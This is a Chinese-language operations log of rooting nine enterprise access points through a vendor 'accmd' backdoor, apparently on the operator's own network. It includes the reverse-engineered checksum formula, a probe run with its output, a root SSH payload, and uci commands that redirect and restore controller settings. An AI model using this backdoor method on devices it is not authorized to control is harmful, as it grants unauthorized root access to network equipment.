# 2026-12-01 现场记录：第二段 root（microAC `accmd` 后门）逐台执行

- 控制端：集客 AC `198.51.100.3` / `198.51.101.11`（同一台双网卡虚拟机，AC 台账 API `apsearch` 只读使用）
- 自建 AC：`198.51.101.185`，监听 `60650/tcp`，回包 `cmd.name = "god"`
- 执行时间：2026-12-01 19:02 – 19:33（配置恢复通道）；19:53 – 19:59（`accmd` 校验式取证与复现）
- 方法来源：恩山集客AP固件root过程和后门接口 https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8489507&fromuid=145784 (出处: 恩山无线论坛)
- 结果：**9 台 AP 全部取得 root 并通过核验，全部回切真实 AC 地址，无终端掉线**（配置恢复通道的 9 台在 19:02–19:33 逐台串行，单台 Wi-Fi 中断 40–60 秒）

## 1. 逐台结果

| AP | 占位地址 | 型号 / 固件 | 写入通道 | 完成时刻 | `id -u` | `grep -c <salt> /etc/shadow` | AC 回切 |
|---|---|---|---|---|---|---|---|
| AP-4 | `198.51.101.131` | N3000 `8.0_2024061700` | 配置恢复 | 19:02 | 0 | 1 | 完成 |
| AP-3 | `198.51.101.107` | AX5RM `7.1_2022032400` | 配置恢复 | 19:07 | 0 | 1 | 完成 |
| AP-6 | `198.51.101.140` | AX1800MI `7.1_2022032400` | 配置恢复 | 19:12 | 0 | 1 | 完成 |
| AP-7 | `198.51.101.141` | AX1800MI `7.1_2022032400` | 配置恢复 + `accmd` | 19:14 / 19:59 | 0 | 1 | 完成 |
| AP-10 | `198.51.100.105` | N3000 `7.2_2022111500` | 配置恢复 | 19:18 | 0 | 1 | 完成 |
| AP-2 | `198.51.101.77` | AX5RM `7.1_2022032400` | 配置恢复 | 19:21 | 0 | 1 | 完成 |
| AP-8 | `198.51.101.198` | AX5RM `7.1_2022032400` | 配置恢复 | 19:25 | 0 | 1 | 完成 |
| AP-5 | `198.51.101.139` | N3000 `8.0_2024061700` | 配置恢复 | 19:29 | 0 | 1 | 完成 |
| AP-9 | `198.51.100.83` | AX5RM `7.1_2022032400` | 配置恢复 | 19:33 | 0 | 1 | 完成 |

- `id -u` 与 shadow 计数在每台 AP 上通过 `10022/tcp` 的 root SSH 读回，非按型号推断。
- `AC 回切`：`uci set system.myap.{private_ac,acip,acurl}` 指回真实 AC、`uci commit system`、`sed -i` 同步 `/tmp/hasac` 与 `/tmp/config.json`、`pkill -f 'apreport\.lua'` 触发重新注册。
- AC 台账复核：9 台 `online=yes`（`198.51.100.83` 在回切后约 90 秒由 `no` 翻回 `yes`，为 `apreport` 重新注册时延）。

## 2. `accmd` 校验式的取证过程

首版按"校验码覆盖数据"的常规假设试了 8 个公式（`md5(data)`、`md5(data..random)`、`md5(model..random)`、`md5(random)`、`md5(data..key)` 等），全部返回 `校验码错误`，说明不能靠猜。

有效的办法是用设备自带的 LuaJIT 反汇编（设备端即有 `lua -b -l`，无需交叉工具链）：

```sh
lua -b -l /tmp/lua_api/api_microac.lua > /tmp/microac_listing.txt
grep -n 'sumhexa\|checksum\|updatecf' /tmp/microac_listing.txt
```

比对分支（节选）：

```text
0065 UGET 7 2 ; 0066 TGETS 7 7 24 "apmodel"      -> v7 = arg2.apmodel
0069 MOV 9 7 ; 0070 KSTR 10 26 "=" ; 0071 MOV 11 5 ; 0072 KSTR 12 27 "-" ; 0073 MOV 13 6
0074 CAT 9 9 13                                  -> v7 .. "=" .. random .. "-" .. lanmac
0075 CALL 8 2 2                                  -> v8 = sumhexa(...)
0076 ISEQV 8 3                                   -> 与请求 checksum 比较
```

`sumhexa` 的定义文件用同一套办法定位（找**赋值侧** `TSETS ... "sumhexa"`，不是调用侧）：

```sh
for f in /tmp/lua_api/*.lua /tmp/jike/*.lua /usr/lib/lua/*.lua; do
  lua -b -l "$f" 2>/dev/null | grep -E 'GSET.*sumhexa|TSETS.*"sumhexa"' && echo "DEFINES -> $f"
done
# DEFINES -> /usr/lib/lua/md5.lua
```

顺带排除一个坑：客户端 `microac_push.lua` 顶部 `"%%%02X"` + `gsub` + `([^%w%.%- ])` 的百分号编码函数是 `encodeURI`，与校验码无关；把校验码按百分号编码发出同样被拒。

## 3. 复现记录（AP-7，198.51.101.141）

19:59 用 `tools/microac/microac_root.py probe` 复跑，明文取惰性 `{"noop":1}`（解包后不是合法配置包，不会改写配置）：

```text
getrandom #1 -> HTTP 200 random='4c9b7879-704c-40'
  try mac#0       checksum=f66d4519f8bf714a7783a86a8b1d99ce
  accmd -> HTTP 200 {"ret":1,"msg":"Update configuration of micro AC"}
[结论] 校验式命中：mac#0 -> ret=1，random 已被消费（已进入 updatecf 分支）
  checksum = md5('AX1800MI=4c9b7879-704c-40-02:00:00:00:00:07')
```

判定依据：`ret=1` 且第二次 `getrandom` 返回新值，说明处理函数已执行到 `remove("/tmp/microac/random.txt")` 之后。

## 4. 副作用与处理

| 现象 | 说明 | 处理 |
|---|---|---|
| `myap.sos` / `myap.hasac` 置 `no`、`myap.acip` 被删 | `accmd` 校验通过后的固定动作（厂商按配置重建处理） | 按 [root 方法](root-method.md#恢复方法) 回切并 `pkill -f 'apreport\.lua'` |
| `/tmp/microac/updatecf` 残留 | 写入的配置包副本，重启即消失 | 删除文件 |
| `10022/tcp` 重启后关闭 | 载荷临时拉起 Dropbear，未接开机服务 | 重新下发载荷，或转[第三部分](root-ssh-persistence.md) 接成开机服务 |
| `198.51.101.140` 在 19:45 后本机侧不可达 | 该 AP 重启后 L3 回程不对称，本机侧 HTTP/SSH 全部 `filtered`，AC 台账侧可达 | 改由 `198.51.101.185` 侧驱动同一脚本 |
| `198.51.101.67`（AP-1） | AC 台账长期 `online=no`，本机侧亦不可达 | 未覆盖，未做任何写操作 |

## 5. 未做的事

- 未使用 ARP 欺骗、未改动 DHCP option 43、未改动 AC 上的任何模板。
- 未对无线驱动、弱信号策略、Wi-Fi 密码做写操作。
- 未在任何脚本中内置口令；`10022` 使用现场既有口令，通过 `SSH_ASKPASS` / 环境变量传入，不落盘。

## 6. probe 命中后的副作用与二次回切（20:26 – 20:35）

第 3 节那次 `probe` 在校验通过后**真实执行了** `accmd` 处理函数，现场表现为 AP-7 脱离本地 AC 注册：

```text
$ uci get system.myap.private_ac   -> 198.51.101.185
$ uci get system.myap.acip         -> Entry not found        # 被 accmd 删除
$ uci get system.myap.hasac        -> no
```

处置（全部经 `10022` root 会话，未重启、未影响在线终端）：

```sh
uci set system.myap.private_ac='198.51.101.11'
uci set system.myap.acip='198.51.101.11'
uci set system.myap.acurl='http://198.51.101.11:60650/acreport'
uci set system.myap.hasac='yes'
uci delete system.myap.sos          # 部署前该键不存在，按基线删除
uci commit system
printf 'http://198.51.101.11:60650/acreport' > /tmp/hasac
sed -i 's#198.51.101.185#198.51.101.11#g' /tmp/config.json
rm -f /tmp/microac/updatecf /tmp/string.sh
```

停掉的 apreport 在 7.1 固件上没有 `pkill` / `nohup` 可用，也没有 procd 服务单元，用固件自带 busybox 守护拉起：

```sh
# 第一次尝试失败：sh: nohup: not found
/sbin/start-stop-daemon -S -b -m -p /tmp/run/apreport.pid -x /usr/bin/lua -- /tmp/jike/apreport.lua
```

20:34:58 起恢复上报（pid 12441）：

```text
apreport[12441]: local ac:http://198.51.101.11:60650/acreport(7799b3d3...)[cost 3.2ms]
apreport[12441]: fingerprint[7799b3d3...] not update, skip
apreport[12441]: actable is empty, continue
```

两点结论，已写回 [root 方法](root-method.md#root-操作步骤)：

1. `probe` 不是零副作用操作，命中校验即触发 `sos`/`hasac`/`acip` 清理，用完必须回切。
2. `system.myap.aconline` 是云端绑定标志（该 AP 未绑定云端，长期为 `offline`），**不能**用它判断本地 AC 注册是否恢复；判据是 apreport 日志中的 `local ac:` 上报记录。
